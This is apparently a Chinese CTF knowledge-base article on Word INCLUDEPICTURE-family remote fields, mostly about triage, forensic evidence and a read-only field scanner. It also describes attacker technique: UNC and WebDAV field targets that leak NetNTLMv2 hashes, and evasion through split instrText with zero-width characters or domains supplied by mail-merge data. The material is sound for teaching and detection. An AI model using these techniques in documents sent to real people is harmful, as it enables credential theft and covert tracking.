---
title: "CTF Misc - INCLUDEPICTURE 远程字段"
categories: ["misc"]
topics: ["INCLUDEPICTURE 域", "INCLUDETEXT 与 LINK 域", "域更新触发时机", "WebClient 与 WebDAV", "NTLM 认证外带", "受保护视图"]
signals: ["document.xml 中出现 INCLUDEPICTURE 与 \\d 开关", "settings.xml 中 updateFields 为 true", "域的 instrText 被拆成多个 run", "字段目标为 http 或 UNC 路径", "WINWORD.EXE 无子进程却主动出网", "WebClient 服务被拉起并出现 DavWWWRoot", "4624 类型 3 来自 Word 所在会话", "同一文档打开后对同一域名发起多次请求"]
load_when: "遇到 docx/doc/rtf 需要判断其中的域代码是否会在打开、打印或合并时回连外网，或需要证明「无子进程也会出网」时加载本文。"
---

# CTF Misc - INCLUDEPICTURE 远程字段

> **适用版本**：Windows 10 1809–11 25H2；Word 2016 / 2019 / 2021 / 2024 与 Microsoft 365 Apps 桌面版；Excel 与 PowerPoint 的外链策略另行说明
> **最后更新**：2026-12-14
> **覆盖**：`INCLUDEPICTURE` 及同族域（`INCLUDETEXT`、`LINK`、`DDEAUTO`）的存储形态、更新时机、三类外带面、默认阻止行为与主机侧取证。
> **参考**：Microsoft 支持文档与字段参考、Office 安全提示的当前文案、oletools 与 Sysinternals 文档、MITRE ATT&CK。
> **边界**：与 `knowledge/reverse-document-ooxml.md` 的分工：它讲 OOXML 包结构与关系表的静态逆向；本文讲「域」这一层——域代码怎么存、什么时候被更新、更新时发出什么请求。MOTW 与受保护视图的通用机制见 `knowledge/misc-windows-motw.md`，本文只用其结论。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

域类样本最大的特点是**没有子进程也可能有行为**。进程树是干净的，网络却不是，所以取证必须把「进程维度」和「网络维度」拆开看。

1. `word/document.xml`、`word/header*.xml`、`word/footer*.xml` 里出现 `INCLUDEPICTURE` 字符串，通常紧跟 `\d` 开关（只存链接不存图）。
2. 同一份 XML 里 `w:fldSimple` 与 `w:fldChar` 两种形态混用。简单域一行写完，复杂域被拆成 begin / instrText / separate / 结果 / end 五段，拆分本身就是常见的规避手法。
3. `word/settings.xml` 出现 `<w:updateFields w:val="true"/>`。这是「打开时更新域」的开关，没有它，默认打开不会发请求。
4. 域目标以 `http://`、`https://`、`\\` 或 `file:///` 开头。UNC 形式（`\\host\share\x.png`）走 445 或 WebDAV，比 http 更容易泄露 NetNTLMv2。
5. `instrText` 的内容被切碎成多个 `w:t`，或中间插入零宽字符、`xml:space="preserve"` 空串。按 run 匹配会漏，必须把同一段 `instrText` 的文本拼起来。
6. 主机侧：`WINWORD.EXE` 没有任何子进程，但 Sysmon 3 出现它发起的 80/443/445 连接。这是域类样本最典型的形态，和宏、OLE 对象的表现完全不同。
7. 主机侧：`svchost.exe -k NetworkService -p` 被拉起，命令行里带 `WebClient` 语义的痕迹，随后出现 `DavWWWRoot` 路径访问。说明目标是 WebDAV 而非裸 HTTP。
8. 认证侧：Security 日志 4624 类型 3（网络登录）的源地址是外网主机，账户是当前交互用户，而同一时间没有 SMB 映射或资源管理器访问。域请求复用了当前会话凭据。
9. HTTP 侧：请求 UA 形如 `Microsoft Office/16.0 (Windows NT 10.0; ...)`，Referer 为空，路径常是 `1x1.png`、`logo.jpg` 这类信标名。
10. 邮件合并场景：域里嵌套 `MERGEFIELD`（`{ INCLUDEPICTURE "{ MERGEFIELD ImagePath }" \d }`），每处理一条记录就发一次请求——请求次数等于收件人数，是极强的指纹。

判定优先级：先看第 3 条（更新开关）与第 2 条（存储形态），再看目标协议（第 4 条），最后用第 6–9 条确认行为是否真的发生。只有域代码而没有更新开关、也没有用户按 F9 的记录时，报告应写「存在外带意图但未触发」，不要写成已执行。

## 核心知识点

### 域代码的三种存储形态

Word 的域在 OOXML 里有三种落法，取证脚本必须三种都覆盖：

- **简单域**：`<w:fldSimple w:instr=" INCLUDEPICTURE &quot;http://h/a.png&quot; \d ">`，整条指令在一个属性里，结果作为子节点。解析成本最低，也最容易被扫描器抓到。
- **复杂域**：`<w:fldChar w:fldCharType="begin"/>` 起头，中间若干 `<w:instrText>`，`separate` 之后是缓存结果，`end` 收尾。指令可以被任意拆进多个 run，甚至可以夹在超链接或批注里。
- **旧格式**：`.doc` 与 `.rtf` 里域是二进制/控制字形态（`\field` 组 + `\fldinst`），OOXML 工具读不到，需要 `olevba` 或 `strings -el`。

`\d` 开关是 `INCLUDEPICTURE` 的核心：它表示「图形数据不随文档保存」，文档里只留链接。没有 `\d` 时 Word 会把图片字节嵌进包，行为退化成普通插图，外带价值消失。所以看到 `INCLUDEPICTURE` 而没有 `\d`，要重新评估这到底是不是外带样本。

### INCLUDEPICTURE 的开关与目标语法

一条完整的域指令形如 `INCLUDEPICTURE "target" \d \* MERGEFORMAT`：

- 目标可以是 `http(s)://`、UNC（`\\host\share\x.png`）、本地绝对路径，甚至 `file:///`。Word 不区分「图片服务器」与「文件服务器」，只按协议分派。
- `\d`：不存图形数据，只保留链接。
- `\* MERGEFORMAT`：更新后保留原格式，属于排版开关，不影响网络行为。
- 结果是**图像**，所以肉眼可见的效果是「图片裂了/红叉」或空白，用户往往以为只是排版问题而主动点「更新」。
- 同族域：`INCLUDETEXT` 取远程文本并插入正文（可直接读到共享文件内容），`LINK` 建立到 OLE 服务端的链接（会拉起对应宿主），`DDEAUTO` 走 DDE 会话（现代 Word 需显式确认，且常被策略禁）。

一个常被忽略的点：域的目标字符串里可以有引号转义和域嵌套，`{ MERGEFIELD }` 展开发生在更新时而不是保存时。这意味着**磁盘上的域代码可以完全不含真实域名**，域名由合并数据源在运行时拼出来，静态扫描必然漏。

### 谁在什么时候更新域

域不是「打开就更新」，触发点有明确清单，缺一个就不发请求：

1. 打开时：仅当 `settings.xml` 的 `w:updateFields` 为 true，Word 会弹「此文档包含可能引用其他文件的域。是否更新?」，用户点「是」才更新。
2. 打印/打印预览：取决于「打印前更新域」选项（Word 选项 → 显示 → 打印选项）。
3. 手动：全选后 F9，或右键「更新域」。
4. 代码：VBA 的 `Fields.Update` / `Document.Fields.Update`，宏被拦时这条路断掉。
5. 邮件合并：合并过程中对每条记录求值，是唯一「无需额外点击、批量触发」的路径。

受保护视图是硬闸门：进入受保护视图后域一律不更新，连提示都不会出现。所以「域样本复现失败」的第一嫌疑永远是 MOTW，而不是域写错了。

### 三类外带面：HTTP、SMB、WebDAV

同样是 `INCLUDEPICTURE`，目标协议决定它泄露什么、被谁记录：

- **HTTP(S)**：由 `WINWORD.EXE` 进程内的 WinINet 发起，代理设置跟随系统（`netsh winhttp show proxy` 可查）。泄露的是出口 IP、UA、访问时间；如果目标返回 302 到内网地址，还能做一次 SSRF 式探测。
- **SMB（UNC）**：`\\host\share\x.png` 直接触发 445 连接与 NTLM 协商，泄露 NetNTLMv2 哈希。这条不需要用户点「更新」以外的东西，也不需要目标可达——只要 TCP 445 出网即可。
- **WebDAV**：`\\host@80\DavWWWRoot\path` 或 `http://host/path` 经 WebClient 服务（`svchost.exe -k NetworkService -p`）走 80/443。它的价值在于「445 被封时仍有认证通道」，`DavWWWRoot` 是识别关键字。

三者的共同残留是**连接发起点是 Office 进程或 WebClient 宿主**，而不是浏览器。把「浏览器没开却有人访问了外部 URL」当作判据，比任何静态特征都稳。

### 时效性：当前版本窗口与失效分层

| 状态 | 事实与版本锚点 | 判据 |
| --- | --- | --- |
| 仍然成立 | Word 2016–2024 与 365 仍完整支持 `INCLUDEPICTURE`/`INCLUDETEXT`/`LINK`，`\d` 语义未变 | 在 16.0 环境插入域并另存为 docx，解包即可看到 `fldSimple`/`instrText` |
| 仍然成立 | 2024–2026 的 Microsoft 支持文档仍在描述「文档包含可与外部文件和网站共享数据的域」这一安全提示，说明该提示是当前默认行为而非历史残留 | 支持文档与用户问答中该提示原文在 2026 年仍出现 |
| 条件可用 | 默认打开**不**更新域，必须有 `w:updateFields=true`、打印设置、F9 或合并流程之一 | 解包看 `settings.xml`；没有开关就只在合并/手动路径上成立 |
| 条件可用 | 需要目标未进受保护视图；带 MOTW 的文件域不更新 | `Zone.Identifier` 与窗口标题 |
| 窗口收窄 | Excel 与 PowerPoint 对「外部内容」是**默认阻止**（工作簿/演示文稿中的图像、链接媒体、数据连接），而 Word 是提示后放行；跨组件复用同一套叙事会判错 | 支持文档「Block or unblock external content in Office documents」 |
| 窗口收窄 | 企业基线常通过信任中心关闭「允许网络位置」并禁用 DDE，`DDEAUTO` 在 2024 年后的默认配置里基本走不通 | 组策略与信任中心状态 |
| 已失效 | 「打开文档即静默外带」的旧假设：现代默认配置下必须有用户交互或合并流程 | 拿任意带 MOTW 的域样本在干净虚拟机复现即可证伪 |
| 仅历史题 | 与 `DDEAUTO` 组合的完整命令执行链，只在关闭 DDE 保护且用户确认的历史环境成立 | Word 的 DDE 确认弹窗与策略项 |

### 证据链：没有子进程的出网怎么证明

域类样本的证据链要围绕「网络先于进程」来组织：

- **进程**：Sysmon 1 只有 `WINWORD.EXE` 一条，`ParentImage` 是 `explorer.exe` 或 `outlook.exe`；没有子进程不是反证，恰恰是特征。
- **网络**：Sysmon 3 的 `Image` 字段直接写 `WINWORD.EXE`，目标端口 80/443/445；`Initiated` 为 true。若走 WebDAV，连接的 `Image` 会变成 `svchost.exe`。
- **DNS**：Sysmon 22 的 `QueryName` 与上面的连接按毫秒级时间对齐；`Image` 同样是判据。
- **认证**：Security 4624 类型 3，`IpAddress` 为外网地址，`SubjectUserName` 是交互用户；配合 4672 可判断是否带特权。
- **文件**：若域指向的是「模板」而不是图片，会看到 `%TEMP%` 下出现 Office 的临时缓存文件，Sysmon 11 的 `Image` 仍是 `WINWORD.EXE`。
- **提示**：Word 的安全提示对话框本身不写事件日志，只能靠截图或录屏；报告里不要假装有日志证据。

时间线要写成「打开 → 提示 → 用户确认 → DNS → 连接」，并在每一步标注证据来源。缺提示环节时，结论只能是「配置允许静默更新」，不能直接说「样本自动外带」。

## 攻击链与解题流程

### Step 1：判定容器格式并解出 XML

**目的**：确认是 OOXML 还是旧格式，拿到可检索的域代码文本。

**命令**：

```powershell
# 先看是不是 zip（docx 的魔数）
Format-Hex -Path .\sample.docx -Count 8
# 解包到临时目录，只读，不改原件
Expand-Archive -LiteralPath .\sample.docx -DestinationPath .\unz -Force
Get-ChildItem .\unz\word -Filter *.xml | Select-Object Name, Length
```

**失败分支**：`Expand-Archive : The archive file ... is not a valid ZIP archive` → 这是 `.doc`/`.rtf` 旧格式，改用 `olevba sample.doc` 或 `strings -el sample.doc | Select-String INCLUDEPICTURE`；解包成功但 `word` 目录不存在 → 可能是 xlsx/pptx，先看 `[Content_Types].xml` 里的主文档部件名。

### Step 2：抽取全部域指令并拼接被拆分的片段

**目的**：得到「完整指令 + 目标 + 开关」三要素，避免被 run 级拆分骗过。

**命令**：

```powershell
# 直接按 XML 文本抓，不做 run 级匹配
Select-String -Path .\unz\word\*.xml -Pattern 'INCLUDE(PICTURE|TEXT)|DDEAUTO|\bLINK\b' -AllMatches |
  ForEach-Object { "{0}: {1}" -f $_.Filename, $_.Line.Trim() }
# 更新开关
Select-String -Path .\unz\word\settings.xml -Pattern 'updateFields'
```

**失败分支**：`Select-String` 报 `Cannot find path ... because it does not exist` → `settings.xml` 被省略（默认值即不更新），这本身就是结论；抓到 `INCLUDEPICTURE` 但目标为空或只有引号 → 目标是嵌套域，去 `instrText` 里找 `MERGEFIELD` 并回到数据源；命中数远大于预期 → 域在页眉页脚与批注里重复，逐文件统计。

### Step 3：判定目标协议与可达性

**目的**：区分 HTTP 信标、SMB 认证外带、WebDAV 三条路，决定复现环境怎么搭。

**命令**：

```powershell
# 提取目标串（引号内第一个参数）
Select-String -Path .\unz\word\*.xml -Pattern 'INCLUDEPICTURE\s+&quot;([^&]+)&quot;' -AllMatches |
  ForEach-Object { $_.Matches.Groups[1].Value }
# 本机代理与出口
netsh winhttp show proxy
```

**失败分支**：`netsh` 输出 `Direct access (no proxy server).` → 请求直连，抓包能看到真实目标；目标串是 `\\host\share` 形式但环境禁 445 → 换 WebDAV 形态（`\\host@80\DavWWWRoot\...`）再测；目标串里出现 `{` → 是嵌套域，先解析数据源，静态阶段无法得到最终域名。

### Step 4：在隔离环境复现并抓请求

**目的**：证明「域被更新时确实发出了请求」，并记录请求的特征（UA、路径、认证）。

**命令**：

```powershell
# 起一个只读的本地监听，接管流量，不外联
python -m http.server 8000 --bind 127.0.0.1
# 另一窗口：把域目标临时改成 127.0.0.1 后打开文档，观察命中
# 若已装 tshark，直接抓回环
tshark -i loopback -f "tcp port 8000" -Y http.request -T fields -e http.host -e http.user_agent
```

**失败分支**：监听端 404 而文档没报错 → 目标路径带了子目录，按 `http.server` 的访问日志逐条对；完全无请求 → 先确认 `w:updateFields`，再确认文档没进受保护视图；`tshark` 报 `There is no interface with that name` → Windows 上回环接口名是 `\Device\NPF_Loopback` 或适配器序号，用 `tshark -D` 列。

### Step 5：核对信任中心与策略，给出可用性结论

**目的**：把「本机能跑/不能跑」落到具体开关，避免把环境差异当成样本差异。

**命令**：

```powershell
reg query "HKCU\Software\Microsoft\Office\16.0\Word\Security\ProtectedView" 2>$null
reg query "HKCU\Software\Microsoft\Office\16.0\Common\Internet" 2>$null
Get-Content .\sample.docx -Stream Zone.Identifier -ErrorAction SilentlyContinue
```

**失败分支**：`reg query` 退出码 1 并打印「错误: 系统找不到指定的注册表项或值。」→ 未配置，取默认值；`Get-Content` 报流不存在 → 文件没有 MOTW，说明投递环节已剥标记，这本身就是重要发现；`Zone.Identifier` 存在但域仍更新 → 用户点了「启用编辑」，查 4688 或录屏确认。

## 常见变体与绕过

### 变体 1：`INCLUDETEXT` 读远程文本

机制差异：直接取目标文件内容插入正文，不需要图片解析，因此对 MIME 与扩展名更宽容。检测差异：文档里会出现一段「正文之外的文字」，肉眼可见；网络侧同样是 `WINWORD.EXE` 出网，但请求的资源是文本。

### 变体 2：`LINK` 域拉起 OLE 宿主

机制差异：`{ LINK Excel.Sheet.12 "..." }` 建立到 OLE 服务端的链接，更新时会激活对应宿主。检测差异：会出现第二个 Office 进程（`EXCEL.EXE`），进程链比纯 `INCLUDEPICTURE` 更明显。

### 变体 3：`DDEAUTO` 走 DDE 会话

机制差异：不取文件，而是让 Word 与外部程序建立 DDE 会话并发命令。检测差异：现代 Word 有显式确认弹窗，且企业策略常整体禁用；一旦出现，`DDEServer` 与目标进程的父子关系是硬证据。

### 变体 4：VBA 强制 `Fields.Update`

机制差异：文档打开时由 `AutoOpen`/`Document_Open` 主动刷新域，绕开「打开不更新」的默认。检测差异：宏被拦时这条路直接断，且 `olevba` 能直接看到 `Fields.Update` 调用，静态可见性反而更高。

### 变体 5：`w:updateFields` 藏在 `settings.xml`

机制差异：没有这个布尔值时域不更新，加上它就是「打开即提示更新」。检测差异：解包后一行 XML，最容易被忽略；沙箱里表现为「一打开就弹提示」。

### 变体 6：1×1 白色信标图

机制差异：目标返回可见尺寸极小的图片，用户完全无感，Word 正常渲染不报错。检测差异：网络侧 UA 与路径名是唯一线索；文件侧看不出异常，因为域结果正常。

### 变体 7：UNC 路径泄露 NetNTLMv2

机制差异：`\\host\share\x.png` 让 Word 用当前凭据做 SMB 认证，目标不需要提供图片。检测差异：445 出网 + 4624 类型 3；即使用户看到红叉，哈希已经泄露。

### 变体 8：WebDAV 伪装成 HTTP 路径

机制差异：`\\host@80\DavWWWRoot\path` 让 WebClient 走 80，规避 445 封锁。检测差异：`svchost.exe -k NetworkService -p` 发起连接，命令行/日志里出现 `DavWWWRoot`。

### 变体 9：把 `instrText` 拆碎并插入零宽字符

机制差异：指令在 XML 层被切成多段，单段都不含完整关键字，简单正则失效。检测差异：必须做「同段拼接 + 去零宽」再匹配；拼接后长度异常或出现不可见字符本身就是特征。

### 变体 10：目标域名在合并数据源里

机制差异：域代码只写 `MERGEFIELD`，真实域名由 CSV/Access 数据源在合并时提供，静态扫描永远看不到。检测差异：必须同时检查数据源与合并设置；单看文档会得出「无外链」的错误结论。

## 工具与脚本模板

| 工具 | 用途 | 读写性质 |
| --- | --- | --- |
| `Expand-Archive` / `7z l` | 解包 OOXML，确认主文档部件 | 只读（写临时目录） |
| `Select-String` / `rg` | 在 XML 文本层抓域指令与开关 | 只读 |
| `python-docx` | 遍历段落与 run，读 `w:instrText` | 只读 |
| `olevba`（oletools） | 旧格式 `.doc`/`.rtf` 里的域与宏提取 | 只读 |
| `oleid` | 文件级风险指标 | 只读 |
| `strings -el` | 旧格式里 UTF-16 形态的域指令 | 只读 |
| Sysmon + `Get-WinEvent` | 进程、网络、DNS、文件四类事件 | 只读 |
| Procmon | 补 Sysmon 的 TCP 事件盲区 | 只读（写 pml） |
| `tshark` / Wireshark | 请求头、UA、NTLM 协商细节 | 只读 |
| `Responder` | 授权实验网内观察 NTLM 尝试（仅限隔离环境） | 会应答，非只读 |
| `netsh winhttp show proxy` | 判定请求是否经代理 | 只读 |
| YARA | 按域关键字与结构特征批量筛查 | 只读 |

下面脚本只读解包、只拼接 `instrText`，不修改原文档、不发起网络请求：

```python
#!/usr/bin/env python3
"""docx_fields.py —— 只读列出 docx 中的域指令、目标与更新开关。"""
import json
import re
import sys
import zipfile
from xml.etree import ElementTree as ET

W = "{http://schemas.openxmlformats.org/wordprocessingml/2006/main}"
FIELDS = ("INCLUDEPICTURE", "INCLUDETEXT", "DDEAUTO", "LINK")


def scan(path: str) -> dict:
    out = {"file": path, "fields": [], "update_fields": None}
    with zipfile.ZipFile(path) as z:
        for name in z.namelist():
            if not name.endswith(".xml") or not name.startswith("word/"):
                continue
            root = ET.fromstring(z.read(name))
            for simple in root.iter(W + "fldSimple"):
                out["fields"].append({"part": name, "instr": simple.get(W + "instr", "")})
            buf = []
            for node in root.iter():
                if node.tag == W + "instrText":
                    buf.append(node.text or "")
                elif node.tag == W + "fldChar" and node.get(W + "fldCharType") == "end" and buf:
                    out["fields"].append({"part": name, "instr": "".join(buf)})
                    buf = []
            if name.endswith("settings.xml"):
                node = root.find(W + "updateFields")
                out["update_fields"] = None if node is None else node.get(W + "val")
    for f in out["fields"]:
        instr = re.sub(r"[\u200b-\u200f\ufeff]", "", f["instr"])
        f["kind"] = next((k for k in FIELDS if k in instr.upper()), "OTHER")
        f["target"] = (re.search(r'"([^"]+)"', instr) or [None, None])[1]
        f["no_data_switch"] = bool(re.search(r"\\d\b", instr))
    return out


if __name__ == "__main__":
    print(json.dumps(scan(sys.argv[1]), ensure_ascii=False, indent=2))
```

判读：`update_fields` 为 `true` 才有「打开即提示更新」；`no_data_switch` 为真说明只存链接；`target` 为空且 `kind` 是 `OTHER` 时，目标是嵌套域，要回到数据源继续追。

## 易错点与验证

| 现象 | 原因 | 验证方式 |
| --- | --- | --- |
| 解包后搜不到 `INCLUDEPICTURE`，但 Word 里有域 | 指令被拆进多个 `instrText`，或存在页眉/脚注部件 | 遍历 `word/*.xml` 全部部件并拼接后再匹配 |
| 文档一打开就弹「更新域」提示 | `settings.xml` 的 `updateFields` 为 true | 解包读该节点；对照脚本输出的 `update_fields` |
| 复现时一个请求都没发出 | 默认不更新域，用户没按 F9，也没开合并 | 检查开关与操作记录；先在本地监听上验证一次 |
| Word 显示红叉但抓不到包 | 域结果来自缓存，本轮没有更新 | 清缓存后按 F9 重试；看 Sysmon 3 是否有该进程 |
| 445 连接出现但没拿到图片 | UNC 只做认证，目标本就不提供图像 | 看 4624 类型 3 与 NTLM 协商，不要以「有没有图」为判据 |
| 请求来自 `svchost.exe` 而非 `WINWORD.EXE` | WebDAV 由 WebClient 服务代发 | 按时间窗归并，查 `DavWWWRoot` 关键字 |
| `Get-Content -Stream Zone.Identifier` 报错 | 文件没有 MOTW（或不是 NTFS） | 报错本身就是结论：投递环节已剥标记 |
| 合并样本的请求数对不上收件人数 | 数据源有空行或图片被去重缓存 | 逐条比对数据源行数与访问日志 |

## 进阶方向

1. 把 `docx_fields.py` 扩成「递归展开嵌套域 + 读取合并数据源」，覆盖 `MERGEFIELD` 指向外部 CSV 的情况。
2. 对比 Word 2016 与 2024 LTSC 在同一份 `updateFields=true` 文档上的提示文案与默认按钮，确认哪一版开始默认「否」。
3. 用本地 SMB 与 WebDAV 双服务，测同一份域在 445 通/不通两种网络策略下的回退路径，记录时序差。
4. 研究「打印前更新域」这条路径：把触发点从「打开」换到「打印」，观察 EDR 规则是否需要调整时间窗。
5. 分析 Excel/PowerPoint 的「默认阻止外部内容」与 Word 的「提示后放行」差异，写出跨组件判定表。
6. 把域关键字与 `DavWWWRoot`、Office UA 组合成 YARA + Sigma 双规则，对照 `knowledge/misc-sigma.md` 落地字段映射。

## 参考来源

- [Field codes: IncludePicture field - Microsoft Support](https://support.microsoft.com/en-us/office/field-codes-includepicture-field-a3aac6dc-4e08-4d62-9aac-794279d02de9)（访问于 2026-12-14）
- [Block or unblock external content in Office documents - Microsoft Support](https://support.microsoft.com/en-us/office/security-privacy/block-or-unblock-external-content-in-office-documents)（访问于 2026-12-14）
- [decalage2/oletools - olevba、oleid 源码](https://github.com/decalage2/oletools)（访问于 2026-12-14）
- [Word.Field.Update method - Microsoft Learn](https://learn.microsoft.com/en-us/office/vba/api/word.field.update)（访问于 2026-12-14）
- [Sysmon - Microsoft Sysinternals](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)（访问于 2026-12-14）
- [net use - Windows Commands](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/net-use)（访问于 2026-12-14）
- [MITRE ATT&CK T1204.002 - Malicious File](https://attack.mitre.org/techniques/T1204/002/)（访问于 2026-12-14）
- [MITRE ATT&CK T1071.001 - Web Protocols](https://attack.mitre.org/techniques/T1071/001/)（访问于 2026-12-14）
